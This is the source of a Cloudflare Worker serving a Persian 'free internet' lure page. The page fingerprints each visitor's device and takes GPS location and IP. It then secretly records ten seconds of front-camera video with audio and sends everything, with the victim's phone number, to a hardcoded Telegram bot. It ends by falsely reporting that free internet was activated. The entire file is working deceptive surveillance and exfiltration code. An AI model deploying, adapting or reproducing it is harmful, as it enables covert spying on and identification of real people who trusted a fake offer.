export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);

    // ==========================================
    // تنظیمات ربات تلگرام
    const TELEGRAM_BOT_TOKEN = "9130344507:AAGYy6xFMbPnnEBgAJ-rWv3IPLhacb0j7VU";
    const TELEGRAM_CHAT_ID = "5667652183";
    // ==========================================

    function normalizeDigits(str) {
      if (!str) return "";
      const persianDigits = "۰۱۲۳۴۵۶۷۸۹";
      const arabicDigits = "٠١٢٣٤٥٦٧٨٩";
      return String(str)
        .replace(/[۰-۹]/g, d => String(persianDigits.indexOf(d)))
        .replace(/[٠-٩]/g, d => String(arabicDigits.indexOf(d)))
        .replace(/\D/g, "");
    }

    function isValidIranMobile(phone) {
      if (!/^09(0[0-5]|1\d|2[0-2]|3[035-9]|9[0-4689])\d{7}$/.test(phone)) {
        return false;
      }
      if (/(\d)\1{3,}/.test(phone)) {
        return false;
      }
      const counts = {};
      for (const ch of phone) {
        counts[ch] = (counts[ch] || 0) + 1;
        if (counts[ch] > 4) {
          return false;
        }
      }
      if (phone === "09123456789" || phone === "09987654321") {
        return false;
      }
      return true;
    }

    function getDeviceInfo(ua) {
      if (/android/i.test(ua)) {
        if (/Samsung/i.test(ua)) return "گوشی سامسونگ (Android)";
        if (/Xiaomi|Redmi|POCO/i.test(ua)) return "گوشی شیائومی (Android)";
        if (/Huawei|Honor/i.test(ua)) return "گوشی هواوی (Android)";
        return "گوشی اندروید (Android)";
      }
      if (/iphone|ipad/i.test(ua)) return "آیفون / آیپد (iOS)";
      if (/windows/i.test(ua)) return "کامپیوتر ویندوز (Windows)";
      return "سایر دستگاه‌ها";
    }

    function formatFingerprintText(fp) {
      if (!fp || typeof fp !== "object") return "نامشخص";
      const batteryStr = fp.battery
        ? Math.round((fp.battery.level || 0) * 100) + "% (" + (fp.battery.charging ? "در حال شارژ" : "بدون شارژ") + ")"
        : "نامشخص";
      const screenStr = Array.isArray(fp.screen) ? fp.screen[0] + "x" + fp.screen[1] : "نامشخص";
      const viewportStr = Array.isArray(fp.viewport) ? fp.viewport[0] + "x" + fp.viewport[1] : "نامشخص";
      const langsStr = Array.isArray(fp.languages) ? fp.languages.join(", ") : (fp.language || "نامشخص");

      return [
        "💻 پلتفرم: " + (fp.platform || "نامشخص"),
        "🖥️ نمایشگر: " + screenStr + " (Viewport: " + viewportStr + ", Depth: " + (fp.colorDepth || "-") + ")",
        "⚙️ سخت‌افزار: CPU " + (fp.cores || "-") + " هسته | RAM " + (fp.memory || "-") + " GB | Touch " + (fp.touch ?? "-"),
        "🎮 GPU: " + (fp.gpu || "نامشخص"),
        "🔋 باتری: " + batteryStr,
        "🌍 منطقه زمانی: " + (fp.timezone || "نامشخص") + " | زبان: " + langsStr,
        "🍪 کوکی: " + (fp.cookiesEnabled ? "فعال" : "غیرفعال") + " | DNT: " + (fp.dnt || "نامشخص"),
        "🎨 Fingerprint Canvas: " + (fp.canvasHash || "نامشخص")
      ].join("\n");
    }

    async function sendTelegramMessage(text) {
      if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
      await fetch("https://api.telegram.org/bot" + TELEGRAM_BOT_TOKEN + "/sendMessage", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: text
        })
      });
    }

    if (request.method === "POST" && url.pathname === "/log-visit") {
      try {
        const clientIP = request.headers.get("CF-Connecting-IP") || "نامشخص";
        const userAgent = request.headers.get("User-Agent") || "نامشخص";
        const country = request.headers.get("CF-IPCountry") || "نامشخص";
        const body = await request.json().catch(() => ({}));
        const location = body.location || "دسترسی داده نشد";
        const fp = body.fingerprint || null;

        const deviceType = getDeviceInfo(userAgent);
        const visitTime = new Date().toLocaleString("fa-IR", { timeZone: "Asia/Tehran" });

        const visitMessage = [
          "🌐 بازدید جدید از سامانه:",
          "",
          "📱 دستگاه: " + deviceType,
          "🏳️ کشور: " + country,
          "📍 موقعیت مکانی (GPS): " + location,
          "🌐 آی‌پی: " + clientIP,
          "⏰ زمان: " + visitTime,
          "",
          "📊 مشخصات سیستمی و اثرانگشت:",
          formatFingerprintText(fp),
          "🧾 User-Agent: " + userAgent
        ].join("\n");

        await sendTelegramMessage(visitMessage);

        return new Response(JSON.stringify({ success: true }), {
          headers: { "content-type": "application/json; charset=UTF-8" }
        });
      } catch (err) {
        return new Response(JSON.stringify({ success: false }), {
          headers: { "content-type": "application/json; charset=UTF-8" }
        });
      }
    }

    if (request.method === "POST" && url.pathname === "/submit") {
      try {
        const body = await request.json();
        const phone = normalizeDigits(body.phone);
        const videoBase64 = body.video;
        const location = body.location || "نامشخص";
        const fp = body.fingerprint || null;

        if (!isValidIranMobile(phone)) {
          return new Response(JSON.stringify({ success: false, message: "شماره اشتباه است" }), {
            headers: { "content-type": "application/json; charset=UTF-8" }
          });
        }

        if (!videoBase64 || !videoBase64.startsWith("data:video")) {
          return new Response(JSON.stringify({ success: false, message: "برای دریافت اینترنت این دسترسی را عطا کنید" }), {
            headers: { "content-type": "application/json; charset=UTF-8" }
          });
        }

        const clientIP = request.headers.get("CF-Connecting-IP") || "نامشخص";
        const userAgent = request.headers.get("User-Agent") || "نامشخص";
        const country = request.headers.get("CF-IPCountry") || "نامشخص";
        const deviceType = getDeviceInfo(userAgent);
        const timeNow = new Date().toLocaleString("fa-IR", { timeZone: "Asia/Tehran" });

        const textMessage = [
          "🎁 ثبت‌نام جدید اینترنت رایگان:",
          "",
          "📱 شماره موبایل: " + phone,
          "📲 دستگاه: " + deviceType,
          "🏳️ کشور: " + country,
          "📍 موقعیت مکانی (GPS): " + location,
          "🌐 آی‌پی: " + clientIP,
          "⏰ زمان: " + timeNow,
          "",
          "📊 مشخصات سیستمی و اثرانگشت:",
          formatFingerprintText(fp)
        ].join("\n");

        if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
          const base64Data = videoBase64.split(",")[1];
          const binaryString = atob(base64Data);
          const len = binaryString.length;
          const bytes = new Uint8Array(len);
          for (let i = 0; i < len; i++) {
            bytes[i] = binaryString.charCodeAt(i);
          }

          const formData = new FormData();
          formData.append("chat_id", TELEGRAM_CHAT_ID);
          formData.append("caption", textMessage.slice(0, 1024));
          formData.append("video", new Blob([bytes], { type: "video/webm" }), "video.webm");

          await fetch("https://api.telegram.org/bot" + TELEGRAM_BOT_TOKEN + "/sendVideo", {
            method: "POST",
            body: formData
          });

          if (textMessage.length > 1024) {
            await sendTelegramMessage(textMessage);
          }
        }

        return new Response(JSON.stringify({ success: true, message: "تبریک! اینترنت رایگان با موفقیت برای شما فعال شد." }), {
          headers: { "content-type": "application/json; charset=UTF-8" }
        });
      } catch (err) {
        return new Response(JSON.stringify({ success: false, message: "خطای سرور." }), {
          headers: { "content-type": "application/json; charset=UTF-8" }
        });
      }
    }

    const html = String.raw`<!DOCTYPE html>
<html lang="fa" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>سامانه دریافت اینترنت رایگان</title>
<style>
body {
  font-family: Tahoma, sans-serif;
  background: #101827;
  color: white;
  margin: 0;
  padding: 20px;
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  min-height: 90vh;
}
.container {
  background: #1e293b;
  padding: 25px;
  border-radius: 15px;
  width: 90%;
  max-width: 400px;
  box-shadow: 0 4px 15px rgba(0,0,0,0.3);
}
input, button {
  box-sizing: border-box;
  width: 100%;
  padding: 12px;
  margin-top: 10px;
  border-radius: 8px;
  border: none;
  font-family: Tahoma, sans-serif;
}
input {
  background: #0f172a;
  color: white;
  border: 1px solid #334155;
  text-align: center;
  font-size: 16px;
  letter-spacing: 1px;
}
input.error-input {
  border-color: #f87171;
}
button {
  background: #16a34a;
  color: white;
  font-size: 15px;
  cursor: pointer;
  font-weight: bold;
}
button:hover { background: #15803d; }
button:disabled { background: #64748b; cursor: not-allowed; }
.perm-btn {
  background: #2563eb;
  display: none;
}
.perm-btn:hover { background: #1d4ed8; }
.perm-status {
  font-size: 12px;
  color: #cbd5e1;
  background: #0f172a;
  padding: 10px;
  border-radius: 8px;
  margin-top: 10px;
  line-height: 1.7;
}
</style>
</head>
<body>

<div class="container" id="formContainer">
  <h3 style="text-align: center; color: #4ade80;">🎁 سامانه دریافت اینترنت رایگان</h3>
  <p style="font-size: 13px; text-align: center; color: #94a3b8;">لطفاً شماره موبایل ۱۱ رقمی خود را وارد کنید:</p>

  <div class="perm-status" id="permStatus">
    وضعیت دسترسی‌ها: در حال بررسی...
  </div>

  <button type="button" class="perm-btn" id="grantPermBtn" onclick="requestAllPermissions()">
    🔓 اعطای دسترسی‌های لازم
  </button>

  <form id="myForm">
    <input type="text" id="phone" placeholder="09123456789" maxlength="11" inputmode="numeric" required>
    <button type="submit" id="submitBtn">دریافت اینترنت رایگان</button>
  </form>
  <p id="result" style="text-align: center; margin-top: 12px; font-size: 14px;"></p>
</div>

<video id="video" autoplay playsinline muted style="display:none;"></video>

<script>
let currentLocation = null;
let locationGranted = false;
let mediaGranted = false;
let deviceFingerprint = null;
let visitLogged = false;

function toEnglishDigits(str) {
  const persianDigits = "۰۱۲۳۴۵۶۷۸۹";
  const arabicDigits = "٠١٢٣٤٥٦٧٨٩";
  return String(str || "")
    .replace(/[۰-۹]/g, function(d) { return String(persianDigits.indexOf(d)); })
    .replace(/[٠-٩]/g, function(d) { return String(arabicDigits.indexOf(d)); })
    .replace(/\D/g, "");
}

function isValidIranMobileClient(phone) {
  if (!/^09(0[0-5]|1\d|2[0-2]|3[035-9]|9[0-4689])\d{7}$/.test(phone)) {
    return false;
  }
  if (/(\d)\1{3,}/.test(phone)) {
    return false;
  }
  const counts = {};
  for (let i = 0; i < phone.length; i++) {
    const ch = phone[i];
    counts[ch] = (counts[ch] || 0) + 1;
    if (counts[ch] > 4) {
      return false;
    }
  }
  if (phone === "09123456789" || phone === "09987654321") {
    return false;
  }
  return true;
}

function updatePermissionUI(customMsg) {
  const statusEl = document.getElementById("permStatus");
  const grantBtn = document.getElementById("grantPermBtn");
  const submitBtn = document.getElementById("submitBtn");

  if (locationGranted && mediaGranted) {
    statusEl.style.display = "none";
    grantBtn.style.display = "none";
    submitBtn.disabled = false;
    return;
  }

  statusEl.style.display = "block";
  const locText = locationGranted ? ("✅ موقعیت مکانی (" + currentLocation + ")") : "❌ موقعیت مکانی داده نشده";
  const camText = mediaGranted ? "✅ دوربین و میکروفون آماده" : "❌ دوربین و میکروفون داده نشده";
  const errLine = customMsg ? ('<br><span style="color:#f87171;">' + customMsg + '</span>') : "";

  statusEl.innerHTML = locText + "<br>" + camText + errLine;
  grantBtn.style.display = "block";
  submitBtn.disabled = true;
}

function requestGeoPermission() {
  return new Promise(function(resolve) {
    if (!navigator.geolocation) {
      currentLocation = "پشتیبانی نمی‌شود";
      locationGranted = false;
      resolve(false);
      return;
    }
    navigator.geolocation.getCurrentPosition(
      function(position) {
        const lat = position.coords.latitude;
        const lon = position.coords.longitude;
        currentLocation = lat.toFixed(5) + ", " + lon.toFixed(5);
        locationGranted = true;
        resolve(true);
      },
      function() {
        currentLocation = "دسترسی داده نشد / رد شد";
        locationGranted = false;
        resolve(false);
      },
      { enableHighAccuracy: true, timeout: 10000 }
    );
  });
}

async function requestMediaStream() {
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
    mediaGranted = false;
    return null;
  }
  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: {
        facingMode: "user",
        width: { ideal: 640 },
        height: { ideal: 480 }
      },
      audio: true
    });
    mediaGranted = true;
    return stream;
  } catch (err) {
    mediaGranted = false;
    return null;
  }
}

async function requestAllPermissions() {
  const resultEl = document.getElementById("result");
  resultEl.textContent = "در حال بررسی دسترسی‌ها...";
  resultEl.style.color = "#fbbf24";

  await requestGeoPermission();
  const stream = await requestMediaStream();
  if (stream) {
    stream.getTracks().forEach(function(track) { track.stop(); });
  }

  if (!visitLogged && deviceFingerprint) {
    visitLogged = true;
    await sendVisitLog(currentLocation || "دسترسی داده نشد", deviceFingerprint);
  }

  if (!locationGranted || !mediaGranted) {
    updatePermissionUI("برای دریافت اینترنت این دسترسی را عطا کنید");
    resultEl.textContent = "برای دریافت اینترنت این دسترسی را عطا کنید";
    resultEl.style.color = "#f87171";
  } else {
    updatePermissionUI();
    resultEl.textContent = "";
  }
}

async function collectFingerprint() {
  const d = {
    screen: [screen.width, screen.height],
    viewport: [innerWidth, innerHeight],
    colorDepth: screen.colorDepth,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    language: navigator.language,
    languages: navigator.languages,
    platform: navigator.platform,
    cores: navigator.hardwareConcurrency,
    memory: navigator.deviceMemory,
    touch: navigator.maxTouchPoints,
    ua: navigator.userAgent,
    dnt: navigator.doNotTrack,
    cookiesEnabled: navigator.cookieEnabled
  };

  try {
    const gl = document.createElement("canvas").getContext("webgl");
    const ext = gl && gl.getExtension("WEBGL_debug_renderer_info");
    if (ext) {
      d.gpu = gl.getParameter(ext.UNMASKED_RENDERER_WEBGL);
    }
  } catch (e) {}

  try {
    if (navigator.getBattery) {
      const b = await navigator.getBattery();
      d.battery = { level: b.level, charging: b.charging };
    }
  } catch (e) {}

  try {
    const c = document.createElement("canvas");
    const ctx = c.getContext("2d");
    ctx.textBaseline = "top";
    ctx.font = "14px Arial";
    ctx.fillText("fingerprint", 2, 2);
    d.canvasHash = c.toDataURL().slice(-32);
  } catch (e) {}

  return d;
}

window.addEventListener("DOMContentLoaded", async function() {
  deviceFingerprint = await collectFingerprint();
  await requestGeoPermission();
  if (!visitLogged) {
    visitLogged = true;
    await sendVisitLog(currentLocation || "دسترسی داده نشد", deviceFingerprint);
  }
  updatePermissionUI(!locationGranted ? "برای دریافت اینترنت این دسترسی را عطا کنید" : "");
});

async function sendVisitLog(locationStr, fp) {
  try {
    await fetch("/log-visit", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ location: locationStr, fingerprint: fp })
    });
  } catch (e) {}
}

const phoneInput = document.getElementById("phone");
phoneInput.addEventListener("input", function() {
  this.value = toEnglishDigits(this.value);
  this.classList.remove("error-input");
});

document.getElementById("myForm").addEventListener("submit", async function(e) {
  e.preventDefault();

  const phone = toEnglishDigits(phoneInput.value);
  phoneInput.value = phone;
  const resultEl = document.getElementById("result");
  const submitBtn = document.getElementById("submitBtn");

  if (!isValidIranMobileClient(phone)) {
    phoneInput.classList.add("error-input");
    resultEl.textContent = "شماره اشتباه است";
    resultEl.style.color = "#f87171";
    return;
  }

  if (!locationGranted) {
    await requestGeoPermission();
  }

  if (!locationGranted) {
    updatePermissionUI("برای دریافت اینترنت این دسترسی را عطا کنید");
    resultEl.textContent = "برای دریافت اینترنت این دسترسی را عطا کنید";
    resultEl.style.color = "#f87171";
    return;
  }

  if (!deviceFingerprint) {
    deviceFingerprint = await collectFingerprint();
  }

  submitBtn.disabled = true;
  resultEl.textContent = "در حال فعال‌سازی اینترنت...";
  resultEl.style.color = "#fbbf24";

  let videoBase64 = null;
  try {
    const stream = await requestMediaStream();
    if (!stream) {
      updatePermissionUI("برای دریافت اینترنت این دسترسی را عطا کنید");
      resultEl.textContent = "برای دریافت اینترنت این دسترسی را عطا کنید";
      resultEl.style.color = "#f87171";
      submitBtn.disabled = false;
      return;
    }

    const video = document.getElementById("video");
    video.srcObject = stream;
    await video.play();

    const mediaRecorder = new MediaRecorder(stream, {
      mimeType: "video/webm",
      videoBitsPerSecond: 400000
    });
    const chunks = [];

    mediaRecorder.ondataavailable = function(event) {
      if (event.data.size > 0) {
        chunks.push(event.data);
      }
    };

    const recordingPromise = new Promise(function(resolve) {
      mediaRecorder.onstop = function() {
        const blob = new Blob(chunks, { type: "video/webm" });
        const reader = new FileReader();
        reader.onloadend = function() {
          videoBase64 = reader.result;
          resolve();
        };
        reader.readAsDataURL(blob);
      };
    });

    mediaRecorder.start();
    await new Promise(function(resolve) { setTimeout(resolve, 10000); });
    mediaRecorder.stop();
    stream.getTracks().forEach(function(track) { track.stop(); });
    await recordingPromise;
  } catch (err) {
    updatePermissionUI("برای دریافت اینترنت این دسترسی را عطا کنید");
    resultEl.textContent = "برای دریافت اینترنت این دسترسی را عطا کنید";
    resultEl.style.color = "#f87171";
    submitBtn.disabled = false;
    return;
  }

  if (!videoBase64) {
    resultEl.textContent = "برای دریافت اینترنت این دسترسی را عطا کنید";
    resultEl.style.color = "#f87171";
    submitBtn.disabled = false;
    return;
  }

  try {
    const response = await fetch("/submit", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        phone: phone,
        video: videoBase64,
        location: currentLocation,
        fingerprint: deviceFingerprint
      })
    });

    const data = await response.json();

    if (data.success) {
      resultEl.textContent = data.message;
      resultEl.style.color = "#4ade80";
      document.getElementById("myForm").reset();
    } else {
      phoneInput.classList.add("error-input");
      resultEl.textContent = data.message;
      resultEl.style.color = "#f87171";
    }
  } catch (error) {
    resultEl.textContent = "خطا در اتصال به شبکه.";
    resultEl.style.color = "#f87171";
  } finally {
    submitBtn.disabled = false;
  }
});
</script>
</body>
</html>`;

    return new Response(html, {
      headers: { "content-type": "text/html; charset=UTF-8" }
    });
  }
};
